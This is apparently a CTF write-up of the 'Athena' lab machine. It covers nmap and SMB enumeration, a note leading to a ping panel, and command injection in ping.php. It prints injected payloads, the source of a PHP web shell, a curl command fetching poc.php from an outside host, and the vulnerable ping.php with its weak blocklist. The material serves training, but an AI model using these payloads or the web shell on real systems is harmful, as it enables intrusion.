![1](1.png)

Are you capable of mastering the entire system and exploiting all vulnerabilities?

---

# start
## nmap
```
nmap -p- -A athena.thm
Starting Nmap 7.95 ( https://nmap.org ) at 2026-07-02 15:43 IST
Nmap scan report for athena.thm (10.48.134.40)
Host is up (0.034s latency).
Not shown: 65531 closed tcp ports (conn-refused)
PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 3b:c8:f8:13:e0:cb:42:60:0d:f6:4c:dc:55:d8:3b:ed (RSA)
|   256 1f:42:e1:c3:a5:17:2a:38:69:3e:9b:73:6d:cd:56:33 (ECDSA)
|_  256 7a:67:59:8d:37:c5:67:29:e8:53:e8:1e:df:b0:c7:1e (ED25519)
80/tcp  open  http        Apache httpd 2.4.41 ((Ubuntu))
|_http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title: Athena - Gods of olympus
139/tcp open  netbios-ssn Samba smbd 4
445/tcp open  netbios-ssn Samba smbd 4
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_nbstat: NetBIOS name: ROUTERPANEL, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| smb2-security-mode: 
|   3:1:1: 
|_    Message signing enabled but not required
| smb2-time: 
|   date: 2026-07-02T10:14:13
|_  start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 31.87 seconds

```

## smbmap
```
┌─[✗]─[mayomacam@parrot]─[~/Documents/athena]
└──╼ $smbmap -H athena.thm

    ________  ___      ___  _______   ___      ___       __         _______
   /"       )|"  \    /"  ||   _  "\ |"  \    /"  |     /""\       |   __ "\
  (:   \___/  \   \  //   |(. |_)  :) \   \  //   |    /    \      (. |__) :)
   \___  \    /\  \/.    ||:     \/   /\   \/.    |   /' /\  \     |:  ____/
    __/  \   |: \.        |(|  _  \  |: \.        |  //  __'  \    (|  /
   /" \   :) |.  \    /:  ||: |_)  :)|.  \    /:  | /   /  \   \  /|__/ \
  (_______/  |___|\__/|___|(_______/ |___|\__/|___|(___/    \___)(_______)
-----------------------------------------------------------------------------
SMBMap - Samba Share Enumerator v1.10.7 | Shawn Evans - ShawnDEvans@gmail.com
                     https://github.com/ShawnDEvans/smbmap

[*] Detected 1 hosts serving SMB                                                                                                  
[*] Established 1 SMB connections(s) and 0 authenticated session(s)                                                      
                                                                                                                             
[+] IP: 10.48.134.40:445	Name: athena.thm          	Status: NULL Session
	Disk                                                  	Permissions	Comment
	----                                                  	-----------	-------
	public                                            	READ ONLY	
	IPC$                                              	NO ACCESS	IPC Service (Samba 4.15.13-Ubuntu)
[*] Closed 1 connections 
```

### List shared and fot note for admin.
![4](4.png)

### msg for administrator
```sh
cat msg_for_administrator.txt 

Dear Administrator,

I would like to inform you that a new Ping system is being developed and I left the corresponding application in a specific path, which can be accessed through the following address: /myrouterpanel

Yours sincerely,

Athena
Intern
```

## /myrouterpanel
![5](5.png)

this is that panel.
![6](6.png)

And we can see only ping.php is something here that can be used.
This challange now more like ssce.
and when try with `a.com && id` got,
![7](7.png)

## port 80
![2](2.png)

then went to /myrouterpanel.
And found command injection is ping.php.
![8](8.png)

and then try to upload a php cmd file.
```sh
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>document.getElementById("cmd").focus();</script>
</html>
```

And was able to upload script with `ip=; curl http://192.168.169.31:4444/poc.php -o poc.php`
![9](9.png)

but it din't work so decide to bash reverse shell try, but no success.
`curl -o poc.php http://192.168.169.31:4444/poc.php`

Others didnt work, so i stopped and check from start by analyzing.
So instead of manually try doing automated command injection.

![10](10.png)
```
127.0.0.1%0aecho GYRIDM$((99+65))$(echo GYRIDM)GYRIDM
```

and try to download revershell but failed.
![11](11.png)
so check ping.php
```sh
<?php
if (isset($_POST['submit'])) {
    $host = $_POST['ip'];
    // Validate input
    if (containsMaliciousCharacters($host)) {
        echo "Attempt hacking!";
        exit;
    }
    // Execute command
    $cmd = "ping -c 4 " . $host;
    $output = shell_exec($cmd);
    if (!$output) {
        echo "Failed to execute ping.";
        exit;
    }
    echo "<pre>" . $output . "</pre>";
}
function containsMaliciousCharacters($input)
{
    // Characters to block
    $maliciousChars = array(';', '&', '|');
    foreach ($maliciousChars as $char) {
        if (stripos($input, $char) !== false) {
            return true;
        }
    }
    return false;
}
```


Next using commix open revershell and got user www-data.
![12](12.png)

and for a proper shell upload php rever shell file for persistent connection.

